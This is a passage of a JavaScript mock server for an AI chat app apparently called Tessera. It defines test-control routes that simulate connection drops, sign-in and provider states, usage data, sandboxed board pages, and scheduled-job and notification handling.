    const n = clients.size;
    state.awayUntil = now() + (Number(url.searchParams.get('for')) || 0); // no new connection before that
    state.dropAttach = url.searchParams.has('again'); // …and once more while a terminal is being attached again
    for (const c of [...clients]) (hard ? c.destroy() : c.close(1012, 'mock drop'));
    log(`dropped ${n} WebSocket connection(s)${hard ? ' (hard)' : ''}`);
    return sendJson(res, 200, { dropped: n });
  }
  if (p === '/__mock/slow' && req.method === 'POST') { // a slow line to the server: it takes `bytes` a second (0: all there is); and from it: `back`
    state.reads = Number(url.searchParams.get('bytes')) || 0;
    state.writes = Number(url.searchParams.get('back')) || 0;
    return sendJson(res, 200, null);
  }
  if (p === '/__mock/updates' && req.method === 'GET') return sendJson(res, 200, { ...updatesHere(), run: undefined });
  if (p === '/__mock/updates' && req.method === 'POST') { // UPDATES: the state a server is in, and how a press goes
    const { quiet, ...to } = JSON.parse((await readBody(req)) || '{}');
    applyUpdates(to);
    return sendJson(res, 200, updatesHere().old ? null : quiet ? updateStatus() : updatesChanged());
  }
  if (p === '/__mock/restart' && req.method === 'POST') { // the server starts again: what it had only in memory is gone, and nobody is told
    for (const [id, r] of state.sessions) if (r.info.private) state.sessions.delete(id);
    for (const c of [...clients]) c.destroy();
    return sendJson(res, 200, null);
  }
  if (p === '/__mock/sign-out' && req.method === 'POST') { // `device` (its name) is signed out, as another device does it
    const device = state.devices.find((d) => d.name === url.searchParams.get('device'));
    if (device) handlers.revoke_device({ id: device.id });
    return sendJson(res, device ? 200 : 404, null);
  }
  if (p === '/__mock/events' && req.method === 'POST') { // these events (an array) to every device, as they are
    for (const e of JSON.parse(await readBody(req, 1 << 26))) {
      // A question in a chat stands there for whoever reads the chat again, too: the only one.
      if (e.type === 'approval_requested') state.sessions.get(e.session_id).approvals = [e.request];
      broadcast(e);
    }
    return sendJson(res, 200, null);
  }
  if (p === '/__mock/chats' && req.method === 'POST') { // chats as they are ([{ info, entries }]), told to every device
    for (const { info, entries } of JSON.parse(await readBody(req, 1 << 28))) {
      state.sessions.set(info.id, newRecord(info, entries));
      broadcast({ type: 'session_updated', session: info });
    }
    return sendJson(res, 200, null);
  }
  if (p === '/__mock/edits' && req.method === 'POST') { // `edit_message`: a server from before it (`mode=old`), or one that can't save (`fail`)
    state.edits = url.searchParams.get('mode');
    return sendJson(res, 200, { mode: state.edits });
  }
  if (p === '/__mock/old-sends' && req.method === 'POST') { // an older server takes a message as often as it comes
    state.oldSends = url.searchParams.get('on') === '1';
    return sendJson(res, 200, null);
  }
  if (p === '/__mock/reset' && req.method === 'POST') {
    const fresh = ['1', 'true', ''].includes(url.searchParams.get('fresh') ?? 'no');
    resetState(fresh);
    state.oldTyped = url.searchParams.get('old_typed') === '1';
    if (url.searchParams.get('legacy_bot_chat_access') === '1') delete state.serverInfo.bot_chat_access;
    if (url.searchParams.get('legacy_settings') === '1') {
      state.legacySettings = true;
      delete state.serverInfo.voice_engine;
      delete state.serverInfo.voice_talk;
    }
    if (url.searchParams.get('legacy_memory') === '1') delete state.memory.personal;
    else if (url.searchParams.get('existing_bots_keep_personal') === '1') {
      for (const bot of state.bots) {
        if (!bot.own_memory || bot.share_user_profile) {
          bot.knows_personal = true;
          state.memory.existing_bots_keep_personal = true;
        }
      }
    }
    if (url.searchParams.get('legacy_notification_policy') === '1') notifyState().noPolicy = true;
    // USAGE (tests): only the rows a test sends, or a server from before it told the hours of a day.
    state.usageRowsOnly = url.searchParams.get('usage') === 'rows';
    state.usageLate = Number(url.searchParams.get('late')) || 0;
    state.usageNoHours = url.searchParams.get('legacy_usage') === '1';
    LEGACY_QUEUE = !!process.env.MOCK_LEGACY_QUEUE || url.searchParams.get('legacy_queue') === '1';
    LEGACY_JOBS = !!process.env.MOCK_LEGACY_JOBS || url.searchParams.get('legacy_jobs') === '1';
    LEGACY_REMINDERS = !!process.env.MOCK_LEGACY_REMINDERS || url.searchParams.get('legacy_reminders') === '1';
    // A truly clean install has only the unsigned-in built-in preset, no
    // reachable local model servers and no conversations.
    if (url.searchParams.get('unconfigured') === '1') {
      state.setupCompleted = false;
      state.serverInfo.default_model = null;
      state.providers = state.providers.filter((x) => x.kind === 'openai_codex').slice(0, 1);
      for (const prov of state.providers) {
        prov.authenticated = false;
        prov.models = [mkModel(prov.id, 'gpt-6-astra', 'gpt-6-astra', 272000, 128000, true, true)];
      }
      state.providerKeys.clear();
      state.sessions.clear();
      state.noLocalModels = url.searchParams.get('found') !== '1'; // `found=1`: AI on this computer and the network
    }
    BROWSER.tabs.clear(); BROWSER.attached.clear(); BROWSER.log.length = 0; BROWSER.frames = 0; BROWSER.acks = 0;
    PAGE_PREVIEWS.clear();
    log(fresh ? 'state reset to a first run (setup not completed, no model)' : 'state reset to seed');
    return sendJson(res, 200, { ok: true, sessions: state.sessions.size, fresh });
  }
  if (p === '/__mock/mosaics/touch' && req.method === 'POST') { // another device changed the layout
    const layout = clone(state.mosaics);
    if (layout.mosaics.length) layout.mosaics[0].name = `${layout.mosaics[0].name} ·`;
    else {
      const recent = [...state.sessions.values()].map((r) => r.info)
        .filter((i) => !i.private && !i.archived && i.kind !== 'subagent').sort((a, b) => b.updated_at - a.updated_at)[0];
      layout.mosaics.push({ id: `mos_${hex(4)}`, name: 'From Pixel Fold', layout: 'dwindle', tiles: [{ id: `tile_${hex(4)}`, ...(recent ? { session_id: recent.id } : {}) }] });
    }
    layout.version = state.mosaics.version + 1;
    log(`mosaics touched (version ${layout.version})`);
    return sendJson(res, 200, setMosaics(layout));
  }
  if (p === '/__mock/usage-row' && req.method === 'POST') { // model requests at exact instants (usage days): one, or a list of them
    let b = {};
    try { b = JSON.parse((await readBody(req)) || '{}'); } catch { return sendJson(res, 400, { code: 'bad_request', message: 'Body must be JSON' }); }
    for (const x of [b].flat()) {
      if (!Number.isFinite(x.ts)) return sendJson(res, 400, { code: 'bad_request', message: 'ts (unix ms) is required' });
      (state.usageRows ??= []).push({ ts: x.ts, provider: x.provider ?? 'openrouter', model: x.model ?? 'mistralai/mistral-small-3.2', kind: x.kind ?? 'chat', input: x.input ?? 1000, output: x.output ?? 100, cache_read: x.cache_read ?? 0, cache_write: x.cache_write ?? 0, fast: x.fast === true });
    }
    return sendJson(res, 200, { ok: true, rows: state.usageRows.length });
  }
  if (p === '/oauth/authorize' || p === '/codex/device') { // SIGN-IN: what stands in for OpenAI's page
    res.writeHead(200, { 'content-type': 'text/html' });
    return res.end('<!doctype html><title>Stand-in</title><p>This stands in for OpenAI’s sign-in page.</p>');
  }
  if (p === '/__mock/sign-in' && req.method === 'POST') {
    // hold=1: nothing ends by itself · next=WHY: the next code isn't given · taken=1: no port on the server · legacy=1: an older
    // server · state=waiting|finishing|signed_in|failed|forget (why, plan, same_as, left=MS) for the attempt of `provider`
    const q = url.searchParams, g = state.signIns, id = q.get('provider') ?? 'openai-codex';
    for (const k of ['hold', 'taken', 'legacy']) if (q.has(k)) g[k] = q.get(k) === '1';
    if (q.has('next')) g.next = q.get('next') || null;
    const a = g.going.get(id);
    if (a && q.has('left')) a.until = Date.now() + Number(q.get('left'));
    if (q.get('state') === 'forget') g.going.clear();
    else if (a && q.get('state') === 'finishing') a.s.state = 'finishing';
    else if (q.has('state')) signInEnds(id, Object.fromEntries(['state', 'why', 'plan', 'same_as'].filter((k) => q.has(k)).map((k) => [k, q.get(k)])));
    if (q.has('out')) { g.out = true; const prov = findProvider(id); prov.authenticated = false; delete prov.account; broadcast({ type: 'providers_changed' }); }
    return sendJson(res, 200, { going: [...g.going.values()], asked: g.asked });
  }
  if (p === '/__mock/claude-account' && req.method === 'POST') { // the user signed another Claude account in (or out) in Claude Code
    const id = url.searchParams.get('id') ?? '';
    const prov = state.providers.find((x) => x.id === id && x.kind === 'claude_code');
    if (!prov) return sendJson(res, 404, { code: 'not_found', message: `no Claude account ${id}` });
    // Signed in there: "Check again" (claude_code_status with refresh) finds it.
    (state.claudeAccountsReady ??= new Set());
    if ((url.searchParams.get('state') ?? 'ready') === 'ready') state.claudeAccountsReady.add(id);
    else {
      state.claudeAccountsReady.delete(id);
      markClaudeAccount(prov, false);
    }
    return sendJson(res, 200, claudeAccountInfo(prov));
  }
  if (p === '/__mock/offline' && req.method === 'POST') { // the computer running Tessera has no internet (`on=0`: it does again)
    state.offline = url.searchParams.get('on') !== '0';
    return sendJson(res, 200, { offline: state.offline });
  }
  if (p === '/__mock/started-at' && req.method === 'POST') { // running at another address than the saved one, as when a port was given at the start
    state.fixedDoor = url.searchParams.get('fixed') === '1';
    if (!state.fixedDoor) movedTo(url.searchParams.get('bind') ?? state.bind);
    return sendJson(res, 200, { saved: state.bind, running: state.boundAt });
  }
  if (p === '/__mock/claude-setup' && req.method === 'POST') { // how `claude_setup` goes from here on
    for (const [k, v] of url.searchParams) {
      if (k === 'ends_at') claudeSetup.ends_at = Number(v);
      else claudeSetup[k] = ['old', 'too_old', 'go'].includes(k) ? v === '1' : v;
    }
    const t = claudeSetup.run && termState().terms.get(claudeSetup.run.terminal);
    return sendJson(res, 200, { ran: claudeSetup.ran, open: !!t, typed: t?.inputs.join('') ?? '' });
  }
  if (p === '/__mock/claude-code' && req.method === 'POST') { // Claude Code installed / signed in or not
    const want = url.searchParams.get('state') ?? 'ready';
    if (!['ready', 'signed_out', 'api_key', 'missing'].includes(want)) return sendJson(res, 400, { code: 'bad_request', message: 'state: ready | signed_out | api_key | missing' });
    setClaudeCode(want);
    return sendJson(res, 200, claudeCodeInfo());
  }
  if (p === '/__mock/secret-entry' && req.method === 'POST') {
    const rec = state.sessions.get(url.searchParams.get('session_id') ?? CLAUDE_CHAT_ID);
    if (!rec) return sendJson(res, 404, { message: 'no chat' });
    const name = 'LAB_LOGIN';
    const callId = `toolu_entry_${hex(4)}`;
    addEntry(rec, { ...A(CALL(callId, 'save_secret', { action: 'request', name, title: 'Lab login', kind: 'login' })), model: rec.info.model, usage: { input: 0, output: 0, cache_read: 0, cache_write: 0 }, stop: 'tool_use' });
    addEntry(rec, R(callId, 'save_secret', 'Not saved yet. Enter it securely in Tessera.', { details: { secret_entry: { name, title: 'Lab login', kind: 'login', url: '' } } }));
    return sendJson(res, 200, { session_id: rec.info.id, call_id: callId });
  }
  if (p === '/__mock/claude-native' && req.method === 'POST') {
    return sendJson(res, 200, claudeNativeFixture(url.searchParams.get('mode') ?? 'weekly', { createSession, addEntry, emitSession }));
  }
  if (p === '/__mock/helper-display' && req.method === 'POST') {
    return sendJson(res, 200, helperDisplayFixture(url.searchParams.get('mode') ?? 'bridge', { createSession, addEntry, emitSession, broadcast, state }));
  }
  if (p === '/__mock/claude-helper' && req.method === 'POST') { // Claude Code's subagent (its own session) is at work again
    const rec = state.sessions.get(CLAUDE_HELPER_ID);
    if (!rec) return sendJson(res, 404, { code: 'not_found', message: 'no Claude helper' });
    rec.info.status = url.searchParams.get('status') ?? 'running';
    rec.info.updated_at = Date.now();
    emitSession(rec);
    return sendJson(res, 200, { status: rec.info.status });
  }
  if (p === '/__mock/daybreak' && req.method === 'POST') {
    const prov = state.providers.find((x) => x.id === (url.searchParams.get('id') ?? 'openai-codex'));
    if (!prov) return sendJson(res, 404, { code: 'not_found', message: 'no such provider' });
    prov.authenticated = url.searchParams.get('authenticated') !== '0';
    const mode = url.searchParams.get('programs') ?? 'blue';
    // `elsewhere`: this one model lists only standard while the others offer Blue
    // (as an account might list gpt-6.1-sol standard only, gpt-6-sol with Blue).
    const only = url.searchParams.get('model') ?? 'gpt-5.5';
    for (const model of prov.models) {
      if (mode === 'missing') delete model.cyber_access_programs;
      else if (mode === 'elsewhere') model.cyber_access_programs = model.id === only ? ['standard'] : ['standard', 'daybreak_blue'];
      else model.cyber_access_programs = mode === 'blue' ? ['standard', 'daybreak_blue'] : mode === 'red' ? ['standard', 'daybreak_red'] : mode === 'empty' ? [] : ['standard'];
    }
    broadcast({ type: 'providers_changed' });
    return sendJson(res, 200, prov);
  }
  if (p === '/__mock/provider-offline' && req.method === 'POST') { // a model server of the user's is switched off (or on again)
    const prov = state.providers.find((x) => x.id === (url.searchParams.get('id') ?? 'local'));
    if (!prov) return sendJson(res, 404, { code: 'not_found', message: 'no such provider' });
    const off = !['0', 'false'].includes(url.searchParams.get('offline') ?? '1');
    if (url.searchParams.has('empty')) prov.models = []; // a server that never listed a model
    if (off) prov.offline = true;
    else delete prov.offline;
    state.retryPlan = retryPlan(url);
    broadcast({ type: 'providers_changed' });
    log(`provider ${prov.id} ${off ? 'offline' : 'answering again'}`);
    return sendJson(res, 200, prov);
  }
  if (p === '/__mock/model-busy' && req.method === 'POST') { // the provider of `model` takes no more requests (without `model`: it does again)
    state.modelBusy = url.searchParams.get('model');
    state.retryPlan = retryPlan(url);
    log(`model ${state.modelBusy ?? 'answers'}${state.modelBusy ? ' busy' : ' again'}`);
    return sendJson(res, 200, {});
  }
  if (p === '/__mock/model-window' && req.method === 'POST') { // what a model server of the user's runs a model with
    const prov = state.providers.find((x) => x.id === (url.searchParams.get('id') ?? 'local'));
    const m = prov?.models.find((x) => x.id === url.searchParams.get('model'));
    if (!m) return sendJson(res, 404, { code: 'not_found', message: 'no such model' });
    const tokens = Number(url.searchParams.get('tokens') ?? 0);
    const server = url.searchParams.get('server') ?? 'ollama';
    if (tokens > 0) m.context_window = tokens;
    refreshWindows();
    const warning = tokens > 0 ? contextWarning(server, tokens) : null;
    if (warning) m.context_warning = warning;
    else delete m.context_warning;
    broadcast({ type: 'providers_changed' });
    log(`model ${prov.id}/${m.id} window ${tokens}`);
    return sendJson(res, 200, m);
  }
  if (p === '/__mock/mosaics/reset' && req.method === 'POST') {
    log('mosaics reset');
    return sendJson(res, 200, setMosaics(EMPTY_MOSAICS()));
  }
  if (p === '/__mock/board' && req.method === 'POST') { // the agent shows a board (and maybe asks on it), no turn needed
    let body = {};
    try { body = JSON.parse((await readBody(req)) || '{}'); } catch { return sendJson(res, 400, { code: 'bad_request', message: 'Body must be JSON' }); }
    const sid = body.session_id ?? [...state.sessions.values()].map((r) => r.info)
      .filter((i) => !i.private && !i.archived && i.kind === 'chat').sort((a, b) => b.updated_at - a.updated_at)[0]?.id;
    try {
      // As an agent's explicit show (`open: true`): its tile goes beside the chat (`place: "none"`: a card only).
      const sample = sampleBoard(body.kind ?? 'topology');
      const board = showBoard(sid, { id: body.id, title: body.title ?? sample.title, content: body.content ?? sample.content }, body.place);
      const ask = body.ask === false ? null : body.ask ?? sample.ask;
      if (ask) askBoard(sid, { id: board.id, prompt: ask.prompt, input: ask.input }, null).then((a) => log(`board ${board.id} answered: ${a.type}`), () => {});
      log(`board ${board.id} (${board.content.type}) shown in ${sid}${ask ? ' with an ask' : ''}`);
      return sendJson(res, 200, state.boards.get(board.id));
    } catch (err) {
      return sendJson(res, 400, { code: err.code ?? 'bad_request', message: err.message });
    }
  }
  if (p === '/__mock/steps-chat' && req.method === 'POST') return sendJson(res, 200, seedStepsChat()); // long runs of browser steps
  if (p === '/__mock/turn-answer' && req.method === 'POST') {
    const { name, finish, base } = JSON.parse((await readBody(req)) || '{}');
    const fixture = JSON.parse(fs.readFileSync(new URL('../tests/fixtures/turn-answers.json', import.meta.url), 'utf8')).find(f => f.name === name);
    if (!fixture) return sendJson(res, 404, { message: 'No such example turn' });
    if (finish) {
      const rec = getRec({ session_id: finish });
      rec.info.preview = base ? computePreview(rec.entries) : truncate(stripMarkdown(('first' in fixture ? fixture.first ?? '' : fixture.answer.at(-1)?.split('\n', 1)[0] ?? '')), 140);
      setStatus(rec, 'idle');
      return sendJson(res, 200, rec.info);
    }
    const rec = createSession({ title: fixture.entries[0].content[0].text, status: 'running' });
    for (const [i, entry] of fixture.entries.entries()) {
      // The real server keeps its check and reply in model history only.
      const visible = withoutCompletion(entry, fixture.entries[i - 1]);
      if (visible) {
        const { seq, ts, ...body } = visible;
        addEntry(rec, body);
      }
    }
    emitSession(rec);
    return sendJson(res, 200, rec.info);
  }
  if (p === '/__mock/goal-scene' && req.method === 'POST') {
    const { id, task, running, answer, bot_id, reports, error } = JSON.parse((await readBody(req)) || '{}');
    if (!/^ses_goal_[a-z0-9_]+$/.test(id) || typeof task?.goal !== 'string') return sendJson(res, 400, { code: 'bad_request', message: 'A goal scene needs an id and a ledger' });
    const model = state.serverInfo.default_model;
    const updated = now() - 60 * MIN;
    const items = [U('Prepare the labels for the exhibit.')];
    if (reports) {
      const notes = ['I found 87 objects on the floor plan and 89 draft labels.', 'The two extras are spare copies for the print desk.', 'The director confirmed the revised opening date.', 'I corrected the month on the last six labels.', 'Each label now has a matching inventory number.', 'Three objects moved to the east wing last week.', 'I checked all three objects against the new room list.', 'The proof uses the new room numbers.', 'Two of the longer labels are hard to follow. I’m checking where to split the sentences without losing the curator’s wording.'];
      notes.forEach((note, i) => {
        const name = i % 2 ? 'read' : 'task';
        const args = i % 2 ? { path: 'labels.md' } : i ? { update: [{ index: i / 2, status: 'done' }, { index: i / 2 + 1, status: 'in_progress' }] } : { plan: task.plan.map((p, j) => ({ ...p, status: j ? 'pending' : 'in_progress' })) };
        items.push(A(note, CALL(`labels-${i}`, name, args)), R(`labels-${i}`, name, 'Checked'));
        if (reports[(i - 1) / 2]) items.push(A(reports[(i - 1) / 2]));
      });
    } else if (error) {
      items.push(A('I’ll check the new labels against the inventory.', CALL('labels', 'read', { path: 'labels.csv' })), R('labels', 'read', 'File not found', { is_error: true }), NOTICE('error', 'I couldn’t read labels.csv. Check the file name and try again.'));
    // At work: between two steps, in the turn its plan was last touched in.
    } else if (running) items.push(A('I have the first draft ready.', CALL('labels', 'read', { path: 'labels.csv' })), R('labels', 'read', 'Checked'));
    else items.push(A(answer ?? 'I have the first draft ready.'));
    const rec = seedSession({ id, title: 'Exhibit labels', model, bot_id, status: running ? 'running' : 'idle', created: updated - MIN, updated,
      items, task: { ...emptyLedger(), ...task, updated_at: updated } }, state.providers);
    state.sessions.set(id, rec);
    emitSession(rec);
    return sendJson(res, 200, { id });
  }
  if (p === '/__mock/live-wall' && req.method === 'POST') { // a turn at work after a long wall of steps
    let body = {};
    try { body = JSON.parse((await readBody(req)) || '{}'); } catch { return sendJson(res, 400, { code: 'bad_request', message: 'Body must be JSON' }); }
    try { return sendJson(res, 200, handlers.mock_live_wall(body)); } catch (err) { return sendJson(res, 400, { code: 'bad_request', message: err.message }); }
  }
  if (p === '/__mock/visual-chat' && req.method === 'POST') { // a chat with many visuals drawn in it
    let body = {};
    try { body = JSON.parse((await readBody(req)) || '{}'); } catch { return sendJson(res, 400, { code: 'bad_request', message: 'Body must be JSON' }); }
    return sendJson(res, 200, seedVisualChat(body));
  }
  if (p === '/__mock/draw-chat' && req.method === 'POST') { // what an agent showed, in every shape (see seedDrawChat)
    let body = {};
    try { body = JSON.parse((await readBody(req, 16 << 20)) || '{}'); } catch { return sendJson(res, 400, { code: 'bad_request', message: 'Body must be JSON' }); }
    return sendJson(res, 200, seedDrawChat(body));
  }
  if (p === '/__mock/drawn' && req.method === 'GET') return sendJson(res, 200, state.drawn ?? []);
  if (p === '/__mock/file-reads' && req.method === 'GET') return sendJson(res, 200, Object.fromEntries([...(state.sharedFiles ?? [])].map(([id, x]) => [id, x.reads ?? 0])));
  // How shared files arrive (video.mjs): { ms: a piece's time, fail: the next N pieces fail, with code and message }.
  // { inside: true }: a server from before `negotiate_pictures`.
  if (p === '/__mock/pictures' && req.method === 'POST') { state.picturesInside = !!JSON.parse(await readBody(req, 1 << 16)).inside; return sendJson(res, 200, {}); }
  if (p === '/__mock/search-pace' && req.method === 'POST') { state.searchPace = JSON.parse((await readBody(req, 1 << 16)) || '{}'); return sendJson(res, 200, state.searchPace); }
  if (p === '/__mock/file-pace' && req.method === 'POST') { state.filePace = JSON.parse((await readBody(req, 1 << 16)) || '{}'); return sendJson(res, 200, state.filePace); }
  if (p === '/__mock/file-asked' && req.method === 'GET') return sendJson(res, 200, Object.fromEntries([...(state.sharedFiles ?? [])].map(([id, x]) => [id, { offsets: x.asked ?? [], most: x.most ?? 0 }])));
  if (p === '/__mock/page-preview' && req.method === 'POST') { // PREVIEW: slow, missing, or an older server without previews
    // `fail=N`: the next N requests fail as a dropped connection would (not "not found"), then they work again.
    state.pagePreview = { delay: Math.max(0, Math.min(10000, Number(url.searchParams.get('delay')) || 0)), missing: url.searchParams.get('missing') === '1', omit: url.searchParams.get('omit') === '1', fail: Math.max(0, Math.min(20, Number(url.searchParams.get('fail')) || 0)), corrupt: Math.max(0, Math.min(20, Number(url.searchParams.get('corrupt')) || 0)) };
    return sendJson(res, 200, state.pagePreview);
  }
  if (p === '/__mock/page-preview' && req.method === 'GET') return sendJson(res, 200, { ...(state.pagePreview ?? {}), calls: state.pagePreviewCalls ?? [] }); // every get_page_preview asked
  if (p === '/__mock/voice-save-delay' && req.method === 'POST') {
    state.voiceSaveDelay = Math.max(0, Math.min(5000, Number(url.searchParams.get('ms')) || 0));
    return sendJson(res, 200, { delay: state.voiceSaveDelay });
  }
  if (p === '/__mock/finds' && req.method === 'POST') { // FILES by name ("@"): slow, or a server from before it ('unknown'); what was asked for
    const { delay } = JSON.parse((await readBody(req, 1 << 16)) || '{}');
    if (delay !== undefined) state.findFiles = delay;
    return sendJson(res, 200, { finds: state.fileFinds ?? [] });
  }
  if (p === '/__mock/sends' && req.method === 'GET') return sendJson(res, 200, state.sends);
  if (p === '/__mock/boards' && req.method === 'GET') return sendJson(res, 200, { boards: [...state.boards.values()], answers: state.answers, signatures: state.signatures });
  if (p === '/__mock/snapshots' && req.method === 'GET') return sendJson(res, 200, state.snapshots);
  // A reachable address for visuals that try to get out (tests: every hit here is an escape).
  if (p === '/__mock/probe') {
    state.probes.push({ method: req.method, query: url.search, dest: req.headers['sec-fetch-dest'] ?? null, at: now() });
    log(`probe hit: ${req.method} ${url.search}`);
    res.writeHead(200, { 'Content-Type': 'text/plain', 'Access-Control-Allow-Origin': '*', 'Cache-Control': 'no-store' });
    return res.end('reached');
  }
  if (p === '/__mock/probes' && req.method === 'GET') return sendJson(res, 200, state.probes);
  if (p === '/__mock/probes' && req.method === 'DELETE') { state.probes.length = 0; return sendJson(res, 200, { ok: true }); }
  if (p === '/__mock/browser' && req.method === 'GET') {
    return sendJson(res, 200, {
      tabs: [...BROWSER.tabs.values()].map((t)=>({...tabInfo(t),size:t.size})),
      attached: Object.fromEntries([...BROWSER.attached].map(([id, m]) => [id, [...m.keys()].filter((c) => clients.has(c)).length])),
      log: BROWSER.log, frames: BROWSER.frames, acks: BROWSER.acks,
    });
  }
  if (p === '/__mock/browser/focus' && req.method === 'POST') { // the page focuses its field by itself (no tap)
    const t = BROWSER.tabs.get(url.searchParams.get('board') ?? '');
    if (!t) return sendJson(res, 404, { code: 'not_found', message: 'no such tab' });
    t.focus = true;
    sendFocus(t);
    return sendJson(res, 200, { ok: true });
  }
  if (p === '/__mock/browser/frames' && req.method === 'POST') {
    const id = url.searchParams.get('board') ?? '';
    const tab = BROWSER.tabs.get(id);
    if (!tab) return sendJson(res, 404, { code: 'not_found', message: 'no such tab' });
    try {
      const frames = JSON.parse(await readBody(req));
      if (!Array.isArray(frames) || frames.length > 20) throw new Error();
      tab.videoFrames = frames;
    } catch { return sendJson(res, 400, { code: 'bad_request', message: 'Expected a list of up to 20 frames' }); }
    for (const s of BROWSER.attached.get(id)?.values() ?? []) s.videoAt = 0;
    pushFrame(id);
    return sendJson(res, 200, { ok: true });
  }
  if (p === '/__mock/browser/reset' && req.method === 'POST') {
    BROWSER.log.length = 0; BROWSER.frames = 0; BROWSER.acks = 0;
    return sendJson(res, 200, { ok: true });
  }
  if (isApi) return sendJson(res, 404, { code: 'not_found', message: `No route for ${req.method} ${p}` });
  const bp = /^\/board\/([A-Za-z0-9_-]+)\/([A-Za-z0-9]+)\/?$/.exec(p);
  if (bp && (req.method === 'GET' || req.method === 'HEAD')) { // board_link pages: no network, framed sandboxed by the UI
    const b = state.boards.get(bp[1]);
    const grant = state.boardTokens.get(bp[1]);
    if (!b || b.content.type !== 'html' || !grant || grant.token !== bp[2] || grant.version !== b.version || grant.expires <= Date.now()) return sendJson(res, 404, { code: 'not_found', message: 'no such whiteboard' });
    const host = req.headers.host;
    const body = boardDocument(b.content.html.replaceAll('__BOARD__', b.id).replaceAll('__ASK__', b.ask?.id ?? '').replaceAll('__PROBE__', `http://127.0.0.1:${PORT}/__mock/probe`).replaceAll('__SAME__', '/api/health?__probe=same'), boardLook(url.searchParams), host);
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Content-Security-Policy': boardCspHeader(host), 'X-Frame-Options': 'SAMEORIGIN', 'Cache-Control': 'no-store', 'Referrer-Policy': 'no-referrer', 'X-DNS-Prefetch-Control': 'off' });
    return res.end(req.method === 'HEAD' ? undefined : body);
  }
  const pp = /^\/preview\/([0-9a-f]+)\/?$/.exec(p);
  if (pp && (req.method === 'GET' || req.method === 'HEAD')) { // preview_page: a note's HTML, no network, framed sandboxed by the UI
    const html = previewPages.get(pp[1]);
    if (html == null) return sendJson(res, 404, { code: 'not_found', message: 'this preview has expired' });
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Content-Security-Policy': boardCspHeader(req.headers.host), 'X-Frame-Options': 'SAMEORIGIN', 'Cache-Control': 'no-store', 'Referrer-Policy': 'no-referrer', 'X-DNS-Prefetch-Control': 'off' });
    return res.end(req.method === 'HEAD' ? undefined : boardDocument(html, boardLook(url.searchParams), req.headers.host));
  }
  if (p.startsWith('/board-lib/') && (req.method === 'GET' || req.method === 'HEAD')) { // module imports from an opaque origin need CORS
    const rel = p.slice('/board-lib/'.length);
    if (!BOARD_LIBS.has(rel)) return sendJson(res, 404, { code: 'not_found', message: 'not found' });
    let data;
    try { data = fs.readFileSync(path.join(BOARD_LIB_DIR, rel)); } catch { return sendJson(res, 404, { code: 'not_found', message: `missing ${rel} (assets/board-lib)` }); }
    res.writeHead(200, { 'Content-Type': 'text/javascript; charset=utf-8', 'Access-Control-Allow-Origin': '*', 'Cache-Control': 'public, max-age=86400', 'Content-Length': data.length });
    return res.end(req.method === 'HEAD' ? undefined : data);
  }
  if (req.method !== 'GET' && req.method !== 'HEAD') {
    res.writeHead(405, { Allow: 'GET, HEAD' });
    return res.end();
  }
  return serveStatic(req, res, p);
}

// ─── Scheduled runs: how each ended, and the end of a schedule (engine/inbox.rs) ───
function scheduleOver(job, t = now()) {
  const once = onceAt(job.schedule);
  if (once && (job.last_run ?? 0) >= once) return 'it ran once, as set';
  if (job.max_runs && (job.runs ?? 0) >= job.max_runs) return job.max_runs === 1 ? 'it ran once, as set' : `it ran ${job.max_runs} times, as set`;
  if (job.until && t >= job.until) return 'its end date came';
  return null;
}
function endSchedule(job, why) {
  job.enabled = false;
  delete job.next_run;
  job.ended = why;
  broadcast({ type: 'job_updated', job });
  if (!onceAt(job.schedule)) addNotification({ title: 'Scheduled task ended', body: `${job.name}: ${why}.`, from: job.name, kind: 'job', source_key: `job_${job.id}`, quiet: true });
  return `Ended the schedule of “${job.name}”: no more runs.`;
}
/** A plain reminder comes: its words, and no chat (engine/scheduled_checks.rs `remind`). `at`: its time, by the clock. */
function remind(job, at) {
  job.runs = (job.runs ?? 0) + 1;
  job.last_run = job.last_end = Math.max(now(), at ?? 0);
  job.last_status = 'notified';
  delete job.last_session;
  state.jobRuns = [{ job_id: job.id, session_id: '', started_at: job.last_run, ended_at: job.last_end, outcome: 'notified' }, ...(state.jobRuns ?? [])];
  const over = job.enabled && scheduleOver(job);
  if (over) Object.assign(job, { enabled: false, ended: over, next_run: undefined });
  else if (job.enabled) job.next_run = nextRun(job.schedule, job.last_run) ?? undefined;
  broadcast({ type: 'job_updated', job });
  const rest = job.prompt.startsWith(job.name) ? job.prompt.slice(job.name.length).trim() : job.prompt;
  addNotification({ title: job.name, body: rest || 'Reminder', says: rest || 'Reminder', from: job.name, kind: 'reminder', source: 'job', source_key: `job_${job.id}` });
}
const JOB_OUTCOME = {
  ok: ['Scheduled task finished', false],
  error: ['Scheduled task failed', true],
  paused: ['Scheduled task paused', true],
  interrupted: ['Scheduled task interrupted', true],
  stopped: ['Scheduled task stopped', false],
};
function jobWorking(job) {
  const rec = job.last_session && state.sessions.get(job.last_session);
  return !!rec && (!!rec.turn || rec.batches.some((b) => !b.summarized && b.agents.some((a) => !a.done))
    || [...state.sessions.values()].some((r) => r.turn && r.info.working_for?.session_id === rec.info.id));
}
function jobRunEnded(job, run, outcome) {
  if (outcome === 'ok' && jobWorking(job)) return; // the helpers' reports still have to arrive
  run.outcome = outcome;
  run.ended_at = now();
  if (state.jobs.includes(job) && job.last_session === run.session_id) {
    job.last_status = outcome;
    job.last_end = run.ended_at;
    broadcast({ type: 'job_updated', job });
  }
  const [title, alert] = JOB_OUTCOME[outcome];
  // An answer leaves one quiet entry for its task, read from the start.
  const said = outcome === 'ok' && plainWords(state.sessions.get(run.session_id)?.info.preview);
  if (said) addNotification({ title, body: `${job.name}: ${said}`, session_id: run.session_id, from: job.name, kind: 'job', source_key: `job_${job.id}`, quiet: true, read: true });
  if (!alert) return;
  addNotification({ title, body: job.name, session_id: run.session_id, from: job.name, kind: 'job', source_key: `job_${job.id}`, alert_reason: 'owner_failure' });
}

// ─── agents' messages (`notify`) and downloadable files ─────────────────────
// Notifications go only to devices that take them (`notify` per device);
// each device sees one once (`ack`), and seeing a chat marks its messages
// seen everywhere. Files are held in memory: `mock_share` adds one (an
// agent's `share_file` call in a chat, or a web view download).
function notifyState() {
  state.notify ??= { list: [], nextId: 1, shown: new Map(), off: new Set(), presence: new Map(), delivered: new Map(), policy: { hourly: false, daily_at: [1080], quiet: false, quiet_from: 1320, quiet_to: 420, sources: [], preset: 'important' } };
  state.sharedFiles ??= new Map();
  return state.notify;
}
function broadcastNotification(n) {
  const ns = notifyState();
